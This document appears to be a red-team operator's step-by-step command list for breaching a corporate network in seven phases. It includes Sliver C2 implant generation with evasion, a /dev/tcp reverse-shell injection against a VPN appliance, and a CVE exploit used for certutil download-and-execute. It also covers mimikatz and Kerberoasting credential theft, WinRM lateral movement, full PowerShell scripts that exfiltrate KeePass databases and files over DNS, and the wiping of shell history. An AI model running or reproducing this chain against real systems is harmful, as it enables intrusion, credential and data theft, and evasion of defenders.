# Attack Command List

## Phase 0
### Kali Linux Red
#### Terminal 1
```bash
sudo ip tuntap add user root mode tun tunnel0
sudo ip link set tunnel0 up
```

```bash
sudo ip tuntap add user root mode tun tunnel1
sudo ip link set tunnel1 up
```

``` bash
sudo ip route add <DMZ_SUBNET>/<DMZ_SUBNET_MASK> dev tunnel0
```

``` bash
sudo ip route add <EMPLOYEE_SUBNET>/<EMPLOYEE_SUBNET_MASK> dev tunnel1
```
#### Terminal 2
``` bash
nc -lnvp 4242
```
#### Terminal 3
```bash
sudo ./proxy -selfcert
```
#### Terminal 4
```bash
cd <PAYLOAD_DIRECTORY>
python3 -m http.server <WEB_SERVER_PORT>
```
#### Terminal 5
```bash
sliver
```

``` bash
sliver > generate --mtls <IP_VPN_CONCENTRATOR>:<SLIVER_C2_PORT> --os windows --arch amd64 --format shellcode --evasion --name <WIN_IMPLANT_NAME> --save <FULL_PATH_TO_PAYLOAD_DIRECTORY>
sliver > generate --mtls <IP_KALI_ATTACKER>:<SLIVER_C2_PORT> --os linux --arch amd64 --format elf --evasion --name <LIN_IMPLANT_NAME> --save <FULL_PATH_TO_PAYLOAD_DIRECTORY>
```
### Windows Red
#### Terminal 1
``` PowerShell
cd <PAYLOAD_DIRECTORY>
iwr -URI http://<IP_KALI_ATTACKER>:<WEB_SERVER_PORT>/<WIN_IMPLANT_NAME> -outfile ./<IMPLANT_NAME>
iwr -URI http://<IP_KALI_ATTACKER>:<WEB_SERVER_PORT>/<WIN_LIGOLO_AGENT> -outfile ./<LIGOLO_AGENT>
```

``` PowerShell
cd <MORPHKATZ_DIRECTORY>
morphkatz.exe <LIGOLO_AGENT>.exe --profile aggressive --variants 10 --seed 1337 --verify unicorn --report morphkatz-coverage.html --stats
cp <OBFUSCATED_LIGOLO_AGENT>.exe <PAYLOAD_DIRECTORY>
```
#### x64 Native Tools Command Prompt for VS
``` Powershell
cd <TENEBRIS_GATE_DIRECTORY>
msbuild SilentForge.sln /p:Configuration=Release /p:Platform=x64
Build\Release\PayloadCrypt.exe <PAYLOAD_DIRECTORY>/<IMPLANT_NAME>.bin Loader\
msbuild SilentForge.sln /p:Configuration=Release /p:Platform=x64 /t:Loader
```
#### Terminal 1
``` cmd
cd <PAYLOAD_DIRECTORY>
python -m http.server <WIN_WEB_SERVER_PORT>
```
### Kali Linux Red
#### Terminal 1
```bash
cd <PAYLOAD_DIRECTORY>
wget http://<IP_WIN_ATTACKER>:<WIN_WEB_SERVER_PORT>/<OBFUSCATED_LIGOLO_AGENT>.exe
wget http://<IP_WIN_ATTACKER>:<WIN_WEB_SERVER_PORT>/<LOADER>.exe
```

```bash
git clone https://github.com/4m3rr0r/CVE-2025-47812-poc.git
nano CVE-2025-47812.py
[Edit PoC timeouts to 600s]
```

``` bash
git clone https://github.com/vdohney/keepass-password-dumper.git
```

``` bash
nano keepass_exfil_script.ps1
[paste the following contents into keepass_exfil_script.ps1]
    $filePath = "<KEEPASS_DATABASE>"  
    $domain = "<ATTACKER_DNS_ZONE>"  

    # Read raw bytes  
    $bytes = [System.IO.File]::ReadAllBytes($filePath)
    
    # Encode as hex because it is DNS-label safe  
    $hex = ($bytes | ForEach-Object { $_.ToString("x2") }) -join ""  

    # DNS labels max out at 63 chars.
    # Keep chunk smaller to allow sequence prefix and avoid resolver weirdness.  
    $chunkSize = 48  
    $chunks = @()  
    for ($i = 0; $i -lt $hex.Length; $i += $chunkSize) {  
        $len = [Math]::Min($chunkSize, $hex.Length - $i)
        $chunks += $hex.Substring($i, $len)
    }  

    # Send metadata first  
    $total = $chunks.Count  
    $meta = "meta-total-$total.$domain"  
    Resolve-DnsName -Name $meta -Type A -ErrorAction SilentlyContinue | Out-Null  
    # Exfiltrate chunks as third-level/subdomain queries  
    for ($i = 0; $i -lt $chunks.Count; $i++) {  
        $seq = "{0:D6}" -f $i  
        $qname = "$seq.$($chunks[$i]).$domain"  
        Resolve-DnsName -Name $qname -Type A -ErrorAction SilentlyContinue | Out-Null
        Start-Sleep -Milliseconds 100  
    }
```

``` bash
nano file_exfil_script.ps1
[paste the following contents into file_exfil_script.ps1]
    $filePath = "<SENSITIVE_FILE_PATH>"  
    $domain = "<ATTACKER_DNS_ZONE>"  

    # Read raw bytes  
    $bytes = [System.IO.File]::ReadAllBytes($filePath)  

    # Encode as hex because it is DNS-label safe  
    $hex = ($bytes | ForEach-Object { $_.ToString("x2") }) -join ""  

    # DNS labels max out at 63 chars.  
    # Keep chunk smaller to allow sequence prefix and avoid resolver weirdness.  
    $chunkSize = 48  
    $chunks = @()  
    for ($i = 0; $i -lt $hex.Length; $i += $chunkSize) {  
        $len = [Math]::Min($chunkSize, $hex.Length - $i)
        $chunks += $hex.Substring($i, $len)
    }  
    
    # Send metadata first  
    $total = $chunks.Count  
    $meta = "meta-total-$total.$domain"  
    Resolve-DnsName -Name $meta -Type A -ErrorAction SilentlyContinue | Out-Null 

    # Exfiltrate chunks as third-level/subdomain queries  
    for ($i = 0; $i -lt $chunks.Count; $i++) {  
        $seq = "{0:D6}" -f $i  
        $qname = "$seq.$($chunks[$i]).$domain"  
        Resolve-DnsName -Name $qname -Type A -ErrorAction SilentlyContinue | Out-Null
        Start-Sleep -Milliseconds <SLEEP_VALUE>  
    }
```
---
## Phase 1
### Kali Linux Red
#### Terminal 1
``` bash
nmap -sT -p- -A -T3 <VPN_CONCENTRATOR_IP_ADDRESS>
```

``` bash
curl https://<VPN_CONCENTRATOR_IP_ADDRESS>
```

``` bash
ffuf -u https://<VPN_CONCENTRATOR_IP_ADDRESS> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -recursion -recursion-depth 2 -rate 10 -t 5 -ac -random-agent
```

``` bash
curl -X POST https://<VPN_CONCENTRATOR_IP_ADDRESS>/admin/ping -H "Content-Type: <CONTENT_TYPE>" -d '<PAYLOAD>'
```
---
## Phase 2
### Kali Linux Red
#### Terminal 1
``` bash
curl -X POST https://<VPN_CONCENTRATOR_IP_ADDRESS>/admin/ping -H "Content-Type: <CONTENT_TYPE>" -d '<ESCAPING> sh -i >& /dev/tcp/<KALI_IP>/4242 0>&1'
```
#### Terminal 2
``` bash
whoami
```

``` bash
pwd
```

``` bash
ip a
```

``` bash
find / -type f -perm -4000 2>/dev/null
find / -type f -executable 2>/dev/null
```

```
ps aux | grep -Ei 'falco|osqueryd|auditd|clamd|crowdstrike|falcon|sentinel|wazuh|suricata|snort' | grep -v grep
```

``` bash
ln -fs /bin/sh /bin/ln
ln
```

``` bash
cat etc/openvpn/server.conf | less
```
---
## Phase 3
### Kali Linux Red
#### Terminal 2
``` bash
mkdir /opt/VPNUpdates
cd /opt/VPNUpdates
wget http://<IP_KALI_ATTACKER>:<WEB_SERVER_PORT>/<LIGOLO_AGENT>
chmod +x <LIGOLO_AGENT>
./<LIGOLO_AGENT> -connect <IP_KALI_ATTACKER>:<LIGOLO_PORT> -ignore-cert -retry
```
#### Terminal 3
``` bash
ligolo-ng >> session
<SESSION_ID>
ligolo-ng >> start --tun tunnel0
```

``` bash
ligolo-ng >> listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
ligolo-ng >> listener_add --addr 0.0.0.0:<VPN_CONCENTRATOR_PORT_1> --to 127.0.0.1:<WEB_SERVER_PORT> --tcp
ligolo-ng >> listener_add --addr 0.0.0.0:<VPN_CONCENTRATOR_PORT_2> --to 127.0.0.1:<SLIVER_C2_PORT> --tcp
```
#### Terminal 2
```bash
wget http://<IP_KALI_ATTACKER>:<WEB_SERVER_PORT>/<LIN_IMPLANT_NAME>
chmod +x <LIN_IMPLANT_NAME>
./<LIN_IMPLANT_NAME>
```
#### Terminal 1
```bash
nmap -sn -T2 <DMZ_SUBNET>/<DMZ_SUBNET_MASK> <EMPLOYEE_SUBNET>/<EMPLOYEE_SUBNET_MASK> <SUBNET_2>/<SUBNET_MASK_2> <SUBNET_3>/<SUBNET_MASK_3> ...
nmap -sT -p- -T2 <BASTION_IP>
nmap -sCV -p 21 <BASTION_IP>
```
---
## Phase 4
### Kali Linux Red
#### Terminal 1
```bash
hydra -L <PATH_TO_USERNAME_LIST> -P <PATH_TO_PASSWORD_LIST> ftp://<BASTION_IP> -t 4 -W 3
```

```bash
cd <EXPLOITS_DIRECTORY>
```

``` bash
# Current domain info
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'whoami /all'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'nltest /domain_trusts'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'net config workstation'

# Domain users
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'net user /domain'

# Domain groups
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'net group /domain'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'net group "Domain Admins" /domain'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'net group "Domain Computers" /domain'

# Installed software
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall /s'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'reg query HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s'  

# Search for relevant files  
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'dir C:\ /s /b | findstr /i "password creds secret key backup vpn config"'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'dir C:\Users\*\Desktop /s'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'dir C:\Users\*\Documents /s'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'dir C:\Users\*\Downloads /s'

# Kerberos configuration
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'nltest /dsgetdc:<DOMAIN>' # modo per fare DC discovery
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'setspn -T <DOMAIN> -Q */*'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'net accounts /domain' # Kerberos policy

# Windows Defender configuration
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'powershell; Get-MpPreference'

# Sliver C2 implant download & execution
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'certutil -urlcache -split -f http://<IP_VPN_CONCENTRATOR>:<VPN_CONCENTRATOR_PORT_1>/<IMPLANT_NAME>.exe C:/Users/<vnd-maint-01>/AppData/Local/VendorUpdates/<IMPLANT_NAME>.exe'
python3 CVE-2025-47812.py -u http://<IP_BASTION> -c 'C:/Users/<vnd-maint-01>/AppData/Local/VendorUpdates/<IMPLANT_NAME>.exe'
```
#### Terminal 5
```bash
sliver > use <WINDOWS_SLIVER_SESSION_ID>
sliver > upload <ABSOLUTE_PATH_TO_PAYLOAD_DIRECTORY> C:/Users/<vnd-maint-01>/AppData/Local/VendorUpdates/<LIGOLO_AGENT>
sliver > execute C:/Users/<vnd-maint-01>/AppData/Local/VendorUpdates/<LIGOLO_AGENT> -- -connect <IP_VPN_CONCENTRATOR>:<LIGOLO_PORT> -ignore-cert -retry
```
#### Terminal 3
``` bash
ligolo-ng >> session
<SESSION_2_ID>
ligolo-ng >> start --tun tunnel1
```

``` bash
ligolo-ng >> listener_add --addr 0.0.0.0:11602 --to 127.0.0.1:11601 --tcp
```
---
## Phase 5
### Kali Linux Red
#### Terminal 1
```bash
nmap -Pn -p 139,445 -sV -O --script smb-enum-shares,smb-enum-users,smb-os-discovery -T2 <COMPANY_SUBNET>/<COMPANY_SUBNET_MASK>
```

``` bash
xfreerdp /u:<emp-usr-01> /p:<random_password> /d:<COMPANY_DOMAIN> /v:<COMPANY_EMPLOYEE_03_IP_ADDRESS>
xfreerdp /u:<emp-usr-02> /p:<random_password> /d:<COMPANY_DOMAIN> /v:<COMPANY_EMPLOYEE_03_IP_ADDRESS>
xfreerdp /u:<emp-usr-03> /p:<random_password> /d:<COMPANY_DOMAIN> /v:<COMPANY_EMPLOYEE_03_IP_ADDRESS>
```
#### Terminal 5
```bash
sliver > use <WINDOWS_SLIVER_SESSION_ID>
sliver > mimikatz 'privilege::debug sekurlsa::logonpasswords'
sliver > rubeus 'kerberoast /user:<SERVICE_ACCOUNT> /simple /rc4opsec /outfile:<PATH>\hashes.txt'
sliver > download <PATH>\hashes.txt <EXPLOIT_DIRECTORY>
```
---
## Phase 6
#### Terminal 5
```bash
sliver > powershell
# answer yes when prompted
sliver > shell >> Enter-PSSession -ComputerName <COMPANY_EMPLOYEE_02> -Credential <DOMAIN>\<SERVICE_ACCOUNT>
# insert password for WinRM when prompted
sliver > shell >> whoami /all
sliver > shell >> net config workstation
sliver > shell >> reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall /s
sliver > shell >> reg query HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s
sliver > shell >> dir C:\ /s /b | findstr /i "password creds secret key backup vpn config"
sliver > shell >> dir C:\Users\*\Desktop /s
sliver > shell >> dir C:\Users\*\Documents /s
sliver > shell >> dir C:\Users\*\Downloads /s
sliver > shell >> cd C:\
sliver > shell >> dir
sliver > shell >> dir C:\CrashReports /s
sliver > shell >> echo "" > C:\Users\<emp-usr-02>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
sliver > shell >> exit

sliver > shell >> Enter-PSSession -ComputerName <COMPANY_EMPLOYEE_01> -Credential <DOMAIN>\<SERVICE_ACCOUNT>
sliver > shell >> whoami /all
sliver > shell >> net config workstation
sliver > shell >> reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall /s
sliver > shell >> reg query HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s
sliver > shell >> dir C:\ /s /b | findstr /i "password creds secret key backup vpn config"
sliver > shell >> dir C:\Users\*\Desktop /s
sliver > shell >> dir C:\Users\*\Documents /s
sliver > shell >> dir C:\Users\*\Downloads /s
sliver > shell >> cd C:\
sliver > shell >> dir
sliver > shell >> dir C:\CrashReports /s
```
#### Terminal 5
```bash
sliver > shell >> cd C:\CrashReports
sliver > shell >> echo <Program.cs_CONTENT> > Program.cs
sliver > shell >> echo <keepass_password_dumper.csproj_CONTENT> > keepass_password_dumper.csproj
# "clip" might be an alternative to use clipboard
sliver > shell >> dotnet run <KEEPASS_DUMP>
```
#### Terminal 5
``` bash
sliver > shell >> echo <KEEPASS_EXFILTRATION_SCRIPT_CONTENT> > <KEEPASS_EXFILTRATION_SCRIPT>.ps1
sliver > shell >> ./<KEEPASS_EXFILTRATION_SCRIPT>.ps1
sliver > shell >> rm <KEEPASS_EXFILTRATION_SCRIPT>.ps1
```
---
## Phase 7
#### Terminal 5
``` bash
sliver > shell >> cd <ABSOLUTE_PATH_TO_SENSITIVE_FILE>
sliver > shell >> echo <FILE_EXFILTRATION_SCRIPT_CONTENT> > <FILE_EXFILTRATION_SCRIPT>.ps1
sliver > shell >> ./<FILE_EXFILTRATION_SCRIPT>.ps1
sliver > shell >> rm ./<EXFILTRATION_SCRIPT>.ps1
sliver > shell >> echo "" > C:\Users\<emp-usr-01>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
sliver > shell >> exit

sliver > shell >> echo "" > C:\Windows\System32\config\systemprofile\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```